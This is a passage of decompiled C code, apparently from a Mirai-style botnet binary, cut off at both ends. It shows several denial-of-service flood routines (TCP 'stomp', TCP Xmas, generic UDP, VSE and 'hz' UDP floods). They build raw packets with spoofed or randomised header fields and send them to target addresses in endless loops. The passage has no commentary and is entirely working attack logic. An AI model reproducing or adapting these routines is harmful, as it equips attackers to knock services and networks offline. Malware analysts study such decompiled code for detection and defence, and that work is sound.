            uVar20 = ntohl(*(uint32_t *)(iVar18 + 0x10));
            uVar21 = rand_next();
            uVar20 = htonl(uVar20 + (uVar21 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar20;
          }
          if (iVar17 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar22;
          }
          if (__hostshort == 0xffff) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar11;
          }
          if (__hostshort_00 == 0xffff) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar11;
          }
          if (__hostshort_01 == 0xffff) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar11;
          }
          if (iVar14 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar22;
          }
          if (iVar15 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar22;
          }
          if (cVar4 != '\0') {
            rand_str((int)__buf + 0x28,iVar16);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar11 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar11;
          uVar12 = htons((short)iVar16 + 0x14);
          uVar11 = checksum_tcpudp(__buf,(int)__buf + 0x14,uVar12,iVar16 + 0x14);
          *(undefined2 *)((int)__buf + 0x24) = uVar11;
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar16 + 0x28,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_tcpstomp @ 00012c64 ----

void attack_method_tcpstomp(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  uint16_t __hostshort;
  uint16_t uVar11;
  uint16_t uVar12;
  undefined2 uVar13;
  void *pvVar14;
  void *pvVar15;
  int iVar16;
  int __fd;
  int iVar17;
  uint uVar18;
  uint32_t uVar19;
  undefined1 *puVar20;
  int iVar21;
  int iVar22;
  sockaddr *__addr;
  void *__buf;
  undefined8 uVar23;
  undefined8 uVar24;
  undefined1 *local_154;
  int local_150 [2];
  sockaddr local_148;
  sockaddr sStack_138;
  undefined1 auStack_128 [20];
  uint16_t local_114;
  byte local_107;
  
  pvVar14 = calloc(param_1,0x10);
  pvVar15 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar11 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar16 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar10 = attack_get_opt_int(param_3,param_4,1);
  __fd = socket(2,3,6);
  iVar21 = DAT_000132f8 + 0x12df4;
  if (__fd != -1) {
    local_150[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_150,4);
    if (iVar17 != -1) {
      local_150[0] = 0;
      if (param_1 != 0) {
        do {
          while (iVar17 = socket(2,1,0), iVar17 != -1) {
            uVar18 = fcntl(iVar17,3,0);
            fcntl(iVar17,4,uVar18 | 0x800);
            local_148.sa_family = 2;
            iVar22 = local_150[0] * 0x18 + param_2;
            uVar19 = *(uint32_t *)(iVar22 + 0x10);
            if (*(byte *)(iVar22 + 0x14) < 0x20) {
              uVar19 = ntohl(uVar19);
              uVar18 = rand_next();
              uVar19 = htonl(uVar19 + (uVar18 >> *(sbyte *)(local_150[0] * 0x18 + param_2 + 0x14)));
            }
            local_148.sa_data._2_4_ = uVar19;
            if (uVar11 == 0xffff) {
              local_148.sa_data._0_2_ = rand_next();
            }
            else {
              local_148.sa_data._0_2_ = htons(uVar11);
            }
            connect(iVar17,&local_148,0x10);
            uVar23 = __time64(0);
            do {
              local_150[1] = 0x10;
              uVar18 = recvfrom(__fd,auStack_128,0x100,0x4000,&sStack_138,
                                (socklen_t *)(local_150 + 1));
              if (uVar18 == 0xffffffff) {
                return;
              }
              if (((sStack_138.sa_data._2_4_ == local_148.sa_data._2_4_) && (0x28 < uVar18)) &&
                 (local_114 == local_148.sa_data._0_2_)) {
                if ((local_107 & 0x12) == 0x12) {
                  iVar17 = local_150[0] * 0x10;
                  *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10) = sStack_138.sa_data._2_4_;
                  uVar19 = ntohl(*(uint32_t *)(local_154 + 4));
                  iVar22 = local_150[0];
                  *(uint32_t *)((int)pvVar14 + iVar17 + 4) = uVar19;
                  uVar19 = ntohl(*(uint32_t *)(local_154 + 8));
                  iVar17 = local_150[0];
                  uVar13 = *(undefined2 *)(local_154 + 2);
                  *(uint32_t *)((int)pvVar14 + iVar22 * 0x10 + 8) = uVar19;
                  *(undefined2 *)((int)pvVar14 + local_150[0] * 0x10 + 0xc) = uVar13;
                  *(undefined2 *)((int)pvVar14 + local_150[0] * 0x10 + 0xe) =
                       local_148.sa_data._0_2_;
                  puVar20 = (undefined1 *)malloc(iVar16 + 0x28);
                  *(undefined1 **)((int)pvVar15 + iVar17 * 4) = puVar20;
                  *puVar20 = 0x45;
                  puVar20[1] = uVar1;
                  uVar12 = htons((uint16_t)(iVar16 + 0x28));
                  *(uint16_t *)(puVar20 + 2) = uVar12;
                  uVar12 = htons(__hostshort);
                  *(uint16_t *)(puVar20 + 4) = uVar12;
                  puVar20[8] = uVar2;
                  local_154 = puVar20 + 0x14;
                  if (cVar3 != '\0') {
                    uVar12 = htons(0x4000);
                    *(uint16_t *)(puVar20 + 6) = uVar12;
                  }
                  iVar17 = DAT_000132fc;
                  puVar20[9] = 6;
                  *(undefined4 *)(puVar20 + 0xc) = **(undefined4 **)(iVar21 + iVar17);
                  *(undefined4 *)(puVar20 + 0x10) =
                       *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10);
                  *(ushort *)(puVar20 + 0x20) = *(ushort *)(puVar20 + 0x20) & 0xee0f | 0x1180;
                  *(undefined4 *)(puVar20 + 0x14) =
                       *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10 + 0xc);
                  *(undefined4 *)(puVar20 + 0x1c) =
                       *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10 + 4);
                  *(undefined4 *)(puVar20 + 0x18) =
                       *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10 + 8);
                  uVar13 = rand_next();
                  *(undefined2 *)(puVar20 + 0x22) = uVar13;
                  puVar20[0x21] =
                       bVar9 & 1 | (bVar8 & 1) << 1 | (bVar7 & 1) << 2 | (bVar6 & 1) << 3 |
                       (bVar5 & 1) << 4 | (bVar4 & 1) << 5 | puVar20[0x21] & 0xc0;
                  rand_str(puVar20 + 0x28,iVar16);
                  goto LAB_0001314c;
                }
                if ((local_107 & 5) != 0) break;
              }
              uVar24 = __time64(0);
            } while ((int)((int)((ulonglong)uVar24 >> 0x20) -
                          ((int)((ulonglong)uVar23 >> 0x20) + (uint)((uint)uVar24 < (uint)uVar23)))
                     < (int)(uint)((uint)uVar24 - (uint)uVar23 < 0xb));
            close(iVar17);
          }
LAB_0001314c:
          local_150[0] = local_150[0] + 1;
        } while (local_150[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_150[0] = 0;
          do {
            __buf = *(void **)((int)pvVar15 + local_150[0] * 4);
            if (__hostshort == 0xffff) {
              uVar13 = rand_next();
              *(undefined2 *)((int)__buf + 4) = uVar13;
            }
            if (cVar10 != '\0') {
              rand_str((int)__buf + 0x28,iVar16);
            }
            *(undefined2 *)((int)__buf + 10) = 0;
            uVar13 = checksum_generic(__buf,0x14);
            *(undefined2 *)((int)__buf + 10) = uVar13;
            iVar21 = *(int *)((int)pvVar14 + local_150[0] * 0x10 + 4);
            *(int *)((int)pvVar14 + local_150[0] * 0x10 + 4) = iVar21 + 1;
            uVar11 = htons((uint16_t)iVar21);
            *(uint *)((int)__buf + 0x18) = (uint)uVar11;
            uVar11 = htons(*(uint16_t *)((int)pvVar14 + local_150[0] * 0x10 + 8));
            *(undefined2 *)((int)__buf + 0x24) = 0;
            *(uint *)((int)__buf + 0x1c) = (uint)uVar11;
            uVar11 = htons((uint16_t)(iVar16 + 0x14));
            uVar13 = checksum_tcpudp(__buf,(int)__buf + 0x14,uVar11,iVar16 + 0x14);
            *(undefined2 *)((int)__buf + 0x24) = uVar13;
            __addr = (sockaddr *)(local_150[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
            sendto(__fd,__buf,iVar16 + 0x28,0x4000,__addr,0x10);
            local_150[0] = local_150[0] + 1;
          } while (local_150[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_tcpxmas @ 00013300 ----

void attack_method_tcpxmas(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  uint16_t __hostshort;
  uint16_t uVar11;
  uint16_t uVar12;
  undefined2 uVar13;
  void *pvVar14;
  void *pvVar15;
  int iVar16;
  int __fd;
  int iVar17;
  uint uVar18;
  uint32_t uVar19;
  undefined1 *puVar20;
  int iVar21;
  int iVar22;
  sockaddr *__addr;
  void *__buf;
  undefined8 uVar23;
  undefined8 uVar24;
  undefined1 *local_154;
  int local_150 [2];
  sockaddr local_148;
  sockaddr sStack_138;
  undefined1 auStack_128 [20];
  uint16_t local_114;
  byte local_107;
  
  pvVar14 = calloc(param_1,0x10);
  pvVar15 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar11 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,1);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,1);
  iVar16 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar10 = attack_get_opt_int(param_3,param_4,1);
  __fd = socket(2,3,6);
  iVar21 = DAT_00013994 + 0x13490;
  if (__fd != -1) {
    local_150[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_150,4);
    if (iVar17 != -1) {
      local_150[0] = 0;
      if (param_1 != 0) {
        do {
          while (iVar17 = socket(2,1,0), iVar17 != -1) {
            uVar18 = fcntl(iVar17,3,0);
            fcntl(iVar17,4,uVar18 | 0x800);
            local_148.sa_family = 2;
            iVar22 = local_150[0] * 0x18 + param_2;
            uVar19 = *(uint32_t *)(iVar22 + 0x10);
            if (*(byte *)(iVar22 + 0x14) < 0x20) {
              uVar19 = ntohl(uVar19);
              uVar18 = rand_next();
              uVar19 = htonl(uVar19 + (uVar18 >> *(sbyte *)(local_150[0] * 0x18 + param_2 + 0x14)));
            }
            local_148.sa_data._2_4_ = uVar19;
            if (uVar11 == 0xffff) {
              local_148.sa_data._0_2_ = rand_next();
            }
            else {
              local_148.sa_data._0_2_ = htons(uVar11);
            }
            connect(iVar17,&local_148,0x10);
            uVar23 = __time64(0);
            do {
              local_150[1] = 0x10;
              uVar18 = recvfrom(__fd,auStack_128,0x100,0x4000,&sStack_138,
                                (socklen_t *)(local_150 + 1));
              if (uVar18 == 0xffffffff) {
                return;
              }
              if (((sStack_138.sa_data._2_4_ == local_148.sa_data._2_4_) && (0x28 < uVar18)) &&
                 (local_114 == local_148.sa_data._0_2_)) {
                if ((local_107 & 0x12) == 0x12) {
                  iVar17 = local_150[0] * 0x10;
                  *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10) = sStack_138.sa_data._2_4_;
                  uVar19 = ntohl(*(uint32_t *)(local_154 + 4));
                  iVar22 = local_150[0];
                  *(uint32_t *)((int)pvVar14 + iVar17 + 4) = uVar19;
                  uVar19 = ntohl(*(uint32_t *)(local_154 + 8));
                  iVar17 = local_150[0];
                  uVar13 = *(undefined2 *)(local_154 + 2);
                  *(uint32_t *)((int)pvVar14 + iVar22 * 0x10 + 8) = uVar19;
                  *(undefined2 *)((int)pvVar14 + local_150[0] * 0x10 + 0xc) = uVar13;
                  *(undefined2 *)((int)pvVar14 + local_150[0] * 0x10 + 0xe) =
                       local_148.sa_data._0_2_;
                  puVar20 = (undefined1 *)malloc(iVar16 + 0x28);
                  *(undefined1 **)((int)pvVar15 + iVar17 * 4) = puVar20;
                  *puVar20 = 0x45;
                  puVar20[1] = uVar1;
                  uVar12 = htons((uint16_t)(iVar16 + 0x28));
                  *(uint16_t *)(puVar20 + 2) = uVar12;
                  uVar12 = htons(__hostshort);
                  *(uint16_t *)(puVar20 + 4) = uVar12;
                  puVar20[8] = uVar2;
                  local_154 = puVar20 + 0x14;
                  if (cVar3 != '\0') {
                    uVar12 = htons(0x4000);
                    *(uint16_t *)(puVar20 + 6) = uVar12;
                  }
                  iVar17 = DAT_00013998;
                  puVar20[9] = 6;
                  *(undefined4 *)(puVar20 + 0xc) = **(undefined4 **)(iVar21 + iVar17);
                  *(undefined4 *)(puVar20 + 0x10) =
                       *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10);
                  *(ushort *)(puVar20 + 0x20) = *(ushort *)(puVar20 + 0x20) & 0xee0f | 0x1180;
                  *(undefined4 *)(puVar20 + 0x14) =
                       *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10 + 0xc);
                  *(undefined4 *)(puVar20 + 0x1c) =
                       *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10 + 4);
                  *(undefined4 *)(puVar20 + 0x18) =
                       *(undefined4 *)((int)pvVar14 + local_150[0] * 0x10 + 8);
                  uVar13 = rand_next();
                  *(undefined2 *)(puVar20 + 0x22) = uVar13;
                  puVar20[0x21] =
                       bVar9 & 1 | (bVar8 & 1) << 1 | (bVar7 & 1) << 2 | (bVar6 & 1) << 3 |
                       (bVar5 & 1) << 4 | (bVar4 & 1) << 5 | puVar20[0x21] & 0xc0;
                  rand_str(puVar20 + 0x28,iVar16);
                  goto LAB_000137e8;
                }
                if ((local_107 & 5) != 0) break;
              }
              uVar24 = __time64(0);
            } while ((int)((int)((ulonglong)uVar24 >> 0x20) -
                          ((int)((ulonglong)uVar23 >> 0x20) + (uint)((uint)uVar24 < (uint)uVar23)))
                     < (int)(uint)((uint)uVar24 - (uint)uVar23 < 0xb));
            close(iVar17);
          }
LAB_000137e8:
          local_150[0] = local_150[0] + 1;
        } while (local_150[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_150[0] = 0;
          do {
            __buf = *(void **)((int)pvVar15 + local_150[0] * 4);
            if (__hostshort == 0xffff) {
              uVar13 = rand_next();
              *(undefined2 *)((int)__buf + 4) = uVar13;
            }
            if (cVar10 != '\0') {
              rand_str((int)__buf + 0x28,iVar16);
            }
            *(undefined2 *)((int)__buf + 10) = 0;
            uVar13 = checksum_generic(__buf,0x14);
            *(undefined2 *)((int)__buf + 10) = uVar13;
            iVar21 = *(int *)((int)pvVar14 + local_150[0] * 0x10 + 4);
            *(int *)((int)pvVar14 + local_150[0] * 0x10 + 4) = iVar21 + 1;
            uVar11 = htons((uint16_t)iVar21);
            *(uint *)((int)__buf + 0x18) = (uint)uVar11;
            uVar11 = htons(*(uint16_t *)((int)pvVar14 + local_150[0] * 0x10 + 8));
            *(undefined2 *)((int)__buf + 0x24) = 0;
            *(uint *)((int)__buf + 0x1c) = (uint)uVar11;
            uVar11 = htons((uint16_t)(iVar16 + 0x14));
            uVar13 = checksum_tcpudp(__buf,(int)__buf + 0x14,uVar11,iVar16 + 0x14);
            *(undefined2 *)((int)__buf + 0x24) = uVar13;
            __addr = (sockaddr *)(local_150[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
            sendto(__fd,__buf,iVar16 + 0x28,0x4000,__addr,0x10);
            local_150[0] = local_150[0] + 1;
          } while (local_150[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_udpgeneric @ 0001399c ----

void attack_method_udpgeneric(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  uint16_t __hostshort;
  uint16_t __hostshort_00;
  uint16_t __hostshort_01;
  uint16_t __hostshort_02;
  uint16_t __hostshort_03;
  uint16_t uVar5;
  undefined2 uVar6;
  void *pvVar7;
  uint uVar8;
  int iVar9;
  int __fd;
  int iVar10;
  undefined1 *puVar11;
  uint32_t uVar12;
  undefined4 uVar13;
  uint uVar14;
  sockaddr *__addr;
  void *__buf;
  size_t local_4c;
  int local_48;
  int local_2c [2];
  
  pvVar7 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,0xffff);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1);
  iVar9 = attack_get_opt_int(param_3,param_4,0x19,
                             **(undefined4 **)(DAT_00013ea0 + 0x13a9c + DAT_00013ea4));
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar10 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar10 != -1) {
      uVar14 = 0x5b4;
      if ((uVar8 & 0xffff) < 0x5b4) {
        uVar14 = uVar8 & 0xffff;
      }
      local_2c[0] = 0;
      if (param_1 != 0) {
        __hostshort_02 = (short)uVar14 + 0x1c;
        __hostshort_03 = (short)uVar14 + 8;
        if (cVar3 == '\0') {
          do {
            iVar10 = local_2c[0];
            puVar11 = (undefined1 *)calloc(0x5e6,1);
            *(undefined1 **)((int)pvVar7 + iVar10 * 4) = puVar11;
            *puVar11 = 0x45;
            puVar11[1] = uVar1;
            uVar5 = htons(__hostshort_02);
            *(uint16_t *)(puVar11 + 2) = uVar5;
            uVar5 = htons(__hostshort);
            puVar11[8] = uVar2;
            *(int *)(puVar11 + 0xc) = iVar9;
            *(uint16_t *)(puVar11 + 4) = uVar5;
            *(undefined4 *)(puVar11 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
            puVar11[9] = 0x11;
            uVar5 = htons(__hostshort_00);
            *(uint16_t *)(puVar11 + 0x14) = uVar5;
            uVar5 = htons(__hostshort_01);
            *(uint16_t *)(puVar11 + 0x16) = uVar5;
            uVar5 = htons(__hostshort_03);
            *(uint16_t *)(puVar11 + 0x18) = uVar5;
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        }
        else {
          do {
            iVar10 = local_2c[0];
            puVar11 = (undefined1 *)calloc(0x5e6,1);
            *(undefined1 **)((int)pvVar7 + iVar10 * 4) = puVar11;
            *puVar11 = 0x45;
            puVar11[1] = uVar1;
            uVar5 = htons(__hostshort_02);
            *(uint16_t *)(puVar11 + 2) = uVar5;
            uVar5 = htons(__hostshort);
            *(uint16_t *)(puVar11 + 4) = uVar5;
            puVar11[8] = uVar2;
            uVar5 = htons(0x4000);
            *(int *)(puVar11 + 0xc) = iVar9;
            *(uint16_t *)(puVar11 + 6) = uVar5;
            *(undefined4 *)(puVar11 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
            puVar11[9] = 0x11;
            uVar5 = htons(__hostshort_00);
            *(uint16_t *)(puVar11 + 0x14) = uVar5;
            uVar5 = htons(__hostshort_01);
            *(uint16_t *)(puVar11 + 0x16) = uVar5;
            uVar5 = htons(__hostshort_03);
            *(uint16_t *)(puVar11 + 0x18) = uVar5;
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        }
      }
      local_48 = uVar14 + 8;
      local_4c = uVar14 + 0x1c;
      do {
        do {
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar10 = local_2c[0] * 0x18 + param_2;
          __buf = *(void **)((int)pvVar7 + local_2c[0] * 4);
          if (*(byte *)(iVar10 + 0x14) < 0x20) {
            uVar12 = ntohl(*(uint32_t *)(iVar10 + 0x10));
            uVar8 = rand_next();
            uVar12 = htonl(uVar12 + (uVar8 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar12;
          }
          if (iVar9 == -1) {
            uVar13 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar13;
          }
          if (__hostshort == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar6;
          }
          if (__hostshort_00 == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar6;
          }
          if (__hostshort_01 == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar6;
          }
          if (cVar4 != '\0') {
            rand_str((int)__buf + 0x1c,uVar14);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar6 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar6;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar6 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_48);
          *(undefined2 *)((int)__buf + 0x1a) = uVar6;
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_4c,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_udpvse @ 00013ea8 ----

void attack_method_udpvse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  uint16_t __hostshort;
  uint16_t __hostshort_00;
  uint16_t __hostshort_01;
  uint16_t uVar4;
  undefined2 uVar5;
  void *pvVar6;
  undefined4 uVar7;
  int __fd;
  int iVar8;
  undefined1 *puVar9;
  uint32_t uVar10;
  uint uVar11;
  int iVar12;
  sockaddr *__addr;
  undefined4 *puVar13;
  void *__buf;
  int local_30;
  int local_2c [2];
  
  pvVar6 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,0xffff);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,0x6987);
  iVar12 = DAT_00014274;
  table_unlock_val(0x14);
  uVar7 = table_retrieve_val(0x14,local_2c);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_30 = 1;
    iVar8 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar8 != -1) {
      local_30 = 0;
      if (param_1 != 0) {
        puVar13 = *(undefined4 **)(iVar12 + 0x13f78 + DAT_00014278);
        do {
          iVar12 = local_30;
          puVar9 = (undefined1 *)calloc(0x80,1);
          *(undefined1 **)((int)pvVar6 + iVar12 * 4) = puVar9;
          *puVar9 = 0x45;
          puVar9[1] = uVar1;
          uVar4 = htons((short)local_2c[0] + 0x20);
          *(uint16_t *)(puVar9 + 2) = uVar4;
          uVar4 = htons(__hostshort);
          *(uint16_t *)(puVar9 + 4) = uVar4;
          puVar9[8] = uVar2;
          if (cVar3 != '\0') {
            uVar4 = htons(0x4000);
            *(uint16_t *)(puVar9 + 6) = uVar4;
          }
          *(undefined4 *)(puVar9 + 0x10) = *(undefined4 *)(local_30 * 0x18 + param_2 + 0x10);
          *(undefined4 *)(puVar9 + 0xc) = *puVar13;
          puVar9[9] = 0x11;
          uVar4 = htons(__hostshort_00);
          *(uint16_t *)(puVar9 + 0x14) = uVar4;
          uVar4 = htons(__hostshort_01);
          *(uint16_t *)(puVar9 + 0x16) = uVar4;
          uVar4 = htons((short)local_2c[0] + 0xc);
          *(uint16_t *)(puVar9 + 0x18) = uVar4;
          *(undefined4 *)(puVar9 + 0x1c) = 0xffffffff;
          util_memcpy(puVar9 + 0x20,uVar7,local_2c[0]);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      }
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar12 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar6 + local_30 * 4);
          if (*(byte *)(iVar12 + 0x14) < 0x20) {
            uVar10 = ntohl(*(uint32_t *)(iVar12 + 0x10));
            uVar11 = rand_next();
            uVar10 = htonl(uVar10 + (uVar11 >> *(sbyte *)(local_30 * 0x18 + param_2 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar10;
          }
          if (__hostshort == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar5;
          }
          if (__hostshort_00 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar5;
          }
          if (__hostshort_01 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar5;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar5 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar5;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar5 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_2c[0] + 0xc);
          *(undefined2 *)((int)__buf + 0x1a) = uVar5;
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_2c[0] + 0x20,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_udphz @ 0001427c ----

void attack_method_udphz(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  uint16_t __hostshort;
  uint16_t __hostshort_00;
  uint16_t __hostshort_01;
  uint16_t uVar4;
  undefined2 uVar5;
  void *pvVar6;
  undefined4 uVar7;
  int __fd;
  int iVar8;
  undefined1 *puVar9;
  uint32_t uVar10;
  uint uVar11;
  int iVar12;
  sockaddr *__addr;
  undefined4 *puVar13;
  void *__buf;
  int local_30;
  int local_2c [2];
  
  pvVar6 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,0xffff);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,0x6987);
  iVar12 = DAT_00014648;
  table_unlock_val(0x15);
  uVar7 = table_retrieve_val(0x15,local_2c);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_30 = 1;
    iVar8 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar8 != -1) {
      local_30 = 0;
      if (param_1 != 0) {
        puVar13 = *(undefined4 **)(iVar12 + 0x1434c + DAT_0001464c);
        do {
          iVar12 = local_30;
          puVar9 = (undefined1 *)calloc(0x80,1);
          *(undefined1 **)((int)pvVar6 + iVar12 * 4) = puVar9;
          *puVar9 = 0x45;
          puVar9[1] = uVar1;
          uVar4 = htons((short)local_2c[0] + 0x20);
          *(uint16_t *)(puVar9 + 2) = uVar4;
          uVar4 = htons(__hostshort);
          *(uint16_t *)(puVar9 + 4) = uVar4;
          puVar9[8] = uVar2;
          if (cVar3 != '\0') {
            uVar4 = htons(0x4000);
            *(uint16_t *)(puVar9 + 6) = uVar4;
          }
          *(undefined4 *)(puVar9 + 0x10) = *(undefined4 *)(local_30 * 0x18 + param_2 + 0x10);
          *(undefined4 *)(puVar9 + 0xc) = *puVar13;
          puVar9[9] = 0x11;
          uVar4 = htons(__hostshort_00);
          *(uint16_t *)(puVar9 + 0x14) = uVar4;
          uVar4 = htons(__hostshort_01);
